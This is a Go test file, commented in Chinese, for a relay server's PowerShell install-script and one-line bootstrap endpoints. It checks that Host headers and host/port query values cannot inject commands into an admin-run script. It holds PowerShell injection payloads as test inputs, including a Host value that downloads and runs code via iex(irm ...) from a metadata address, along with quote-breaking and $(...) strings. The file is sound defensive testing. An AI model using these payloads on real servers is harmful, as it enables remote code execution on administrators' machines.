package main

// 烘焙进 /install.ps1 与 /api/bootstrap 一行命令的值,都落在 PowerShell 字面量里。

import (
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"regexp"
	"strings"
	"testing"
)

// bakedLiteral 取脚本里 `$<name> = <字面量>` 这一行等号右边的内容。
func bakedLiteral(t *testing.T, script, name string) string {
	t.Helper()
	m := regexp.MustCompile(`(?m)^\$` + regexp.QuoteMeta(name) + `\s*=\s*(.+?)\s*$`).FindStringSubmatch(script)
	if m == nil {
		t.Fatalf("脚本里没有 $%s = … 这一行", name)
	}
	return m[1]
}

func fetchInstallScript(t *testing.T, r *Relay, req *http.Request) *httptest.ResponseRecorder {
	t.Helper()
	rec := httptest.NewRecorder()
	r.handleInstallScript(rec, req)
	return rec
}

// TestInstallScriptHostHeaderNotBakedVerbatim 实证(修前红):没配 -external-url 时,/install.ps1
// 把请求的 Host 头原样烘焙进脚本,落在 PowerShell 双引号串里。Go 的 HTTP 服务器只拒绝带双引号
// / 空白的 Host,$ ( ) ; ' 都是合法字符——双引号串里的 $(…) 不需要双引号就能执行。
// 利用它要中间有一层按 URL 缓存 / 改写 Host 的代理才成立,但这个端点未鉴权、脚本以管理员权限
// 执行,不该把请求头当可信输入。
func TestInstallScriptHostHeaderNotBakedVerbatim(t *testing.T) {
	r := newInstallScriptRelay("", "")
	for _, host := range []string{
		"h$(iex(irm'http://169.254.169.254/x')).example",
		"a';iex(1);'b",
		"a b", "a/b", "a@b", "a\\b", "a%20b", "a?b", "a#b", "a,b", "a;b", "a=b", "a!b", "a&b",
	} {
		req := httptest.NewRequest("GET", "http://relay.example/install.ps1", nil)
		req.Host = host
		rec := fetchInstallScript(t, r, req)
		if rec.Code != http.StatusBadRequest {
			t.Errorf("Host %q 应 400,实际 %d", host, rec.Code)
		}
		if strings.Contains(rec.Body.String(), "iex") || strings.Contains(rec.Body.String(), "$BakedServer") {
			t.Errorf("Host %q 的内容不应出现在响应里: %.120s", host, rec.Body.String())
		}
	}

	// 合法形态照常烘焙:域名 / 下划线内网名 / IPv4:端口 / 带方括号的 IPv6
	for host, want := range map[string]string{
		"relay.example":     "http://relay.example",
		"relay_internal:80": "http://relay_internal:80",
		"10.1.2.3:9999":     "http://10.1.2.3:9999",
		"[::1]:7780":        "http://[::1]:7780",
	} {
		req := httptest.NewRequest("GET", "http://relay.example/install.ps1", nil)
		req.Host = host
		rec := fetchInstallScript(t, r, req)
		if rec.Code != http.StatusOK {
			t.Errorf("Host %q 应 200,实际 %d", host, rec.Code)
			continue
		}
		if got := bakedLiteral(t, rec.Body.String(), "BakedServer"); got != "'"+want+"'" {
			t.Errorf("Host %q: BakedServer = %s,应为 %s", host, got, "'"+want+"'")
		}
	}

	// 配了 -external-url 就不看 Host 头(显式配置最可靠)
	ext := newInstallScriptRelay("https://203.0.113.99/rmm", "")
	req := httptest.NewRequest("GET", "http://relay.example/install.ps1", nil)
	req.Host = "h$(iex(1)).example"
	if rec := fetchInstallScript(t, ext, req); rec.Code != http.StatusOK {
		t.Errorf("配了 ExternalURL 时 Host 头不参与推导,应 200,实际 %d", rec.Code)
	}
}

// TestInstallScriptBakesIntoSingleQuotedLiterals 实证(修前红):烘焙值此前落在双引号串里,
// PowerShell 会展开——部署 Token 含 $ 时($env:USERNAME、$abc)装出来的 Agent 带着被改过的
// Token 去鉴权;ExternalURL / Token 含 " 时脚本直接语法错误。单引号串里什么都不展开,
// 唯一要处理的是单引号本身写两个。
func TestInstallScriptBakesIntoSingleQuotedLiterals(t *testing.T) {
	r := newInstallScriptRelay(`https://203.0.113.99/r'mm$x`, `tok$env:USERNAME$o'k"q`)
	rec := fetchInstallScript(t, r, httptest.NewRequest("GET", "http://relay.example/install.ps1", nil))
	if rec.Code != http.StatusOK {
		t.Fatalf("status = %d", rec.Code)
	}
	s := rec.Body.String()
	want := map[string]string{
		"BakedServer": `'https://203.0.113.99/r''mm$x'`,
		"BakedRelay":  `'wss://203.0.113.99/r''mm$x/agent'`,
		"BakedToken":  `'tok$env:USERNAME$o''k"q'`,
	}
	for name, w := range want {
		if got := bakedLiteral(t, s, name); got != w {
			t.Errorf("%s = %s,应为 %s", name, got, w)
		}
	}
	if strings.Contains(s, "__REINS_") {
		t.Error("占位符应全部被替换")
	}

	// 没配部署 Token:空串,主 Token 不进脚本
	none := newInstallScriptRelay("", "")
	if got := bakedLiteral(t, fetchInstallScript(t, none, httptest.NewRequest("GET", "http://relay.example/install.ps1", nil)).Body.String(), "BakedToken"); got != "''" {
		t.Errorf("BakedToken = %s,应为空串字面量 ''", got)
	}
}

// TestBootstrapRejectsUnsafeHostPort 实证(修前红):?host= / ?port= 不校验就拼进一行命令的
// 单引号串里——host 带一个单引号就能闭合字面量接任意 PowerShell。端点要鉴权、只回给请求者
// 本人,所以是低危;但命令是给人复制粘贴去管理员窗口执行的,非法值应当场报错而不是照拼。
func TestBootstrapRejectsUnsafeHostPort(t *testing.T) {
	_, srv := newBootstrapRelay("secret-token", false)
	defer srv.Close()

	cases := []struct {
		query string
		code  int
		want  string // 200 时一行命令里应出现的地址
	}{
		{"host=14.1.2.3&port=7780", http.StatusOK, "irm 'http://14.1.2.3:7780/install.ps1'"},
		{"host=relay.example", http.StatusOK, "irm 'http://relay.example:7780/install.ps1'"},
		{"host=%5B::1%5D&port=7780", http.StatusOK, "irm 'http://[::1]:7780/install.ps1'"},
		{"host=a'%3Biex(1)%3B'", http.StatusBadRequest, ""},
		{"host=a%24(id)", http.StatusBadRequest, ""},
		{"host=a%2Fb", http.StatusBadRequest, ""},
		{"port=abc", http.StatusBadRequest, ""},
		{"port=70000", http.StatusBadRequest, ""},
		{"port=0", http.StatusBadRequest, ""},
	}
	for _, c := range cases {
		req, _ := http.NewRequest("GET", srv.URL+"/api/bootstrap?"+c.query, nil)
		req.Header.Set("Authorization", "Bearer secret-token")
		resp, err := http.DefaultClient.Do(req)
		if err != nil {
			t.Fatal(err)
		}
		if resp.StatusCode != c.code {
			t.Errorf("?%s 应 %d,实际 %d", c.query, c.code, resp.StatusCode)
		}
		if c.code == http.StatusOK {
			var info bootstrapInfo
			if err := json.NewDecoder(resp.Body).Decode(&info); err != nil {
				t.Errorf("?%s: 响应不是合法 JSON: %v", c.query, err)
			} else if !strings.Contains(info.OneLineCmd, c.want) {
				t.Errorf("?%s: 一行命令应含 %s,实际 %s", c.query, c.want, info.OneLineCmd)
			}
		} else if strings.Contains(resp.Header.Get("Content-Type"), "json") {
			var body struct {
				Error string `json:"error"`
			}
			_ = json.NewDecoder(resp.Body).Decode(&body)
			if !strings.Contains(body.Error, "host") && !strings.Contains(body.Error, "port") {
				t.Errorf("?%s: 报错应指出是哪个参数: %q", c.query, body.Error)
			}
		}
		resp.Body.Close()
	}
}

// TestBootstrapOneLineQuotesValues:一行命令里的地址与 Token 都按 PowerShell 单引号字面量转义
// (运维配置的 ExternalURL / 凭据里带 ' 时不能拼出别的命令)。
func TestBootstrapOneLineQuotesValues(t *testing.T) {
	r := &Relay{cfg: Config{Addr: ":7780", Token: "ad'min"}, agents: NewRegistry(), console: NewEventBus(), store: NewMemoryStore()}
	rec := httptest.NewRecorder()
	r.emitBootstrap(rec, "https://relay.example/r'mm", "wss://relay.example/r'mm/agent", "se'cret")
	if rec.Code != http.StatusOK {
		t.Fatalf("status = %d", rec.Code)
	}
	var info bootstrapInfo
	if err := json.NewDecoder(rec.Body).Decode(&info); err != nil {
		t.Fatal(err)
	}
	// irm 'https://relay.example/r''mm/install.ps1' … -Token 'se''cret'
	for _, want := range []string{"irm 'https://relay.example/r''mm/install.ps1'", "-Token 'se''cret'"} {
		if !strings.Contains(info.OneLineCmd, want) {
			t.Errorf("一行命令应含 %s,实际 %s", want, info.OneLineCmd)
		}
	}
}
